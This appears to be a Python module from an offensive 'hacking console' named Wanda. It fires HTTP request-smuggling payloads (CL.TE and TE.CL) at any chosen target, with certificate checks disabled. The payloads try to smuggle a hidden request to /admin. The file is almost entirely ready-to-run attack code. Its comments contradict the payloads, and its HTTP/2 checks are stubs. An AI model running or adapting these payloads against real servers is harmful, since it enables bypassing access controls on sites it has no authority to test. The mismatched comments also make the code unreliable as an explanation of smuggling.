# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/web_h2_smuggle.py — NEW FILE. HTTP/2 request smuggling checks.
import socket
import ssl
import struct
import time
from core.colors import C, module, info, found, warn, err, success, divider
from core.http import get_client

MODULE_INFO = {
    "name": "web_h2_smuggle",
    "category": "web",
    "description": "HTTP/2 request smuggling — CL.TE, TE.CL, H2.CL, H2.TE probes",
    "short_desc": "HTTP/2 smuggling",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "TARGET": None,
    "METHOD": "POST",
    "SMUGGLE_TYPES": "cl.te,te.cl,h2.cl,h2.te",
    "TIMEOUT": "10",
}
REQUIRED = ["TARGET"]


def _http1_smuggle_cl_te(host, port, use_tls, timeout):
    """Test classic CL.TE smuggling over HTTP/1.1."""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(timeout)
        s.connect((host, port))
        if use_tls:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            s = ctx.wrap_socket(s, server_hostname=host)
        # CL.TE payload: Content-Length says 13 but body has 6+7=13 bytes
        # the second request "GPOST /admin" is smuggled
        payload = (
            f"POST / HTTP/1.1\r\n"
            f"Host: {host}\r\n"
            f"Content-Type: application/x-www-form-urlencoded\r\n"
            f"Content-Length: 44\r\n"
            f"Transfer-Encoding: chunked\r\n"
            f"\r\n"
            f"0\r\n"
            f"\r\n"
            f"POST /admin HTTP/1.1\r\n"
            f"Host: {host}\r\n"
            f"\r\n"
        ).encode()
        s.sendall(payload)
        time.sleep(1)
        s.settimeout(timeout)
        try:
            data = s.recv(4096).decode("utf-8", "ignore")
            return data
        except socket.timeout:
            return ""
        finally:
            s.close()
    except Exception as e:
        return None


def _http1_smuggle_te_cl(host, port, use_tls, timeout):
    """Test TE.CL smuggling."""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(timeout)
        s.connect((host, port))
        if use_tls:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            s = ctx.wrap_socket(s, server_hostname=host)
        # TE.CL: Transfer-Encoding chunked, Content-Length hides body length
        payload = (
            f"POST / HTTP/1.1\r\n"
            f"Host: {host}\r\n"
            f"Content-Length: 4\r\n"
            f"Transfer-Encoding: chunked\r\n"
            f"\r\n"
            f"5c\r\n"
            f"GPOST /admin HTTP/1.1\r\n"
            f"Content-Length: 15\r\n"
            f"\r\n"
            f"x=1\r\n"
            f"0\r\n"
            f"\r\n"
        ).encode()
        s.sendall(payload)
        time.sleep(1)
        try:
            data = s.recv(4096).decode("utf-8", "ignore")
            return data
        except socket.timeout:
            return ""
        finally:
            s.close()
    except Exception:
        return None


def _h2_check(host, port, use_tls, timeout):
    """Check HTTP/2 with httpx if available."""
    try:
        import httpx
        url = f"https://{host}:{port}" if use_tls else f"http://{host}:{port}"
        with httpx.Client(http2=True, timeout=timeout, verify=False) as client:
            r = client.get(url)
            return {"http_version": r.http_version, "status": r.status_code}
    except ImportError:
        return {"_error": "httpx not installed"}
    except Exception as e:
        return {"_error": str(e)}


def run(options, findings=None):
    target = options["TARGET"].strip()
    timeout = int(options.get("TIMEOUT", "10"))
    smuggle_types = [s.strip().lower() for s in options.get("SMUGGLE_TYPES", "").split(",") if s.strip()]

    client = get_client(findings.workspace if findings else "default")
    module("HTTP/2 REQUEST SMUGGLING")

    import urllib.parse
    if "://" not in target:
        target = "https://" + target
    parsed = urllib.parse.urlparse(target)
    host = parsed.hostname
    port = parsed.port or (443 if parsed.scheme == "https" else 80)
    use_tls = parsed.scheme == "https"

    info(f"Target: {host}:{port}  (tls={use_tls})")
    info(f"Types: {', '.join(smuggle_types)}")

    # 1. HTTP/2 version check
    divider()
    info("HTTP/2 support check...")
    h2 = _h2_check(host, port, use_tls, timeout)
    if "_error" in h2:
        warn(f"httpx check: {h2['_error']}")
    else:
        info(f"HTTP version: {h2['http_version']}  status: {h2['status']}")
        if h2["http_version"] != "HTTP/2":
            info("target only speaks HTTP/1.1 — H2 smuggle not applicable")

    # 2. CL.TE
    if "cl.te" in smuggle_types:
        divider()
        info("testing CL.TE smuggling...")
        resp = _http1_smuggle_cl_te(host, port, use_tls, timeout)
        if resp:
            info(f"response length: {len(resp)}")
            info(f"first 200: {resp[:200]}")
            if "admin" in resp.lower() or "smuggled" in resp.lower():
                found("CL.TE smuggling — smuggled request appears in response")
                if findings:
                    findings.add_vuln({
                        "type": "http_smuggling_cl_te",
                        "url": target,
                        "detail": "CL.TE smuggling — smuggled /admin in response",
                    }, severity="HIGH")
            elif "400" in resp and "bad request" in resp.lower():
                info("400 Bad Request — server rejected malformed smuggling")
            else:
                info("response looks normal — no smuggling evidence")

    # 3. TE.CL
    if "te.cl" in smuggle_types:
        divider()
        info("testing TE.CL smuggling...")
        resp = _http1_smuggle_te_cl(host, port, use_tls, timeout)
        if resp:
            info(f"response length: {len(resp)}")
            info(f"first 200: {resp[:200]}")
            if "admin" in resp.lower():
                found("TE.CL smuggling — smuggled request appears in response")
                if findings:
                    findings.add_vuln({
                        "type": "http_smuggling_te_cl",
                        "url": target,
                        "detail": "TE.CL smuggling — smuggled /admin in response",
                    }, severity="HIGH")

    # 4. H2.CL / H2.TE
    if "h2.cl" in smuggle_types or "h2.te" in smuggle_types:
        divider()
        info("H2.CL / H2.TE: need h2 library for full test")
        info("note: H2 smuggling requires h2 frame manipulation + HPACK")
        info("recommendation: use smuggler.py (PortSwigger) for full H2 smuggling")

    divider()
    success("HTTP/2 smuggling checks complete")
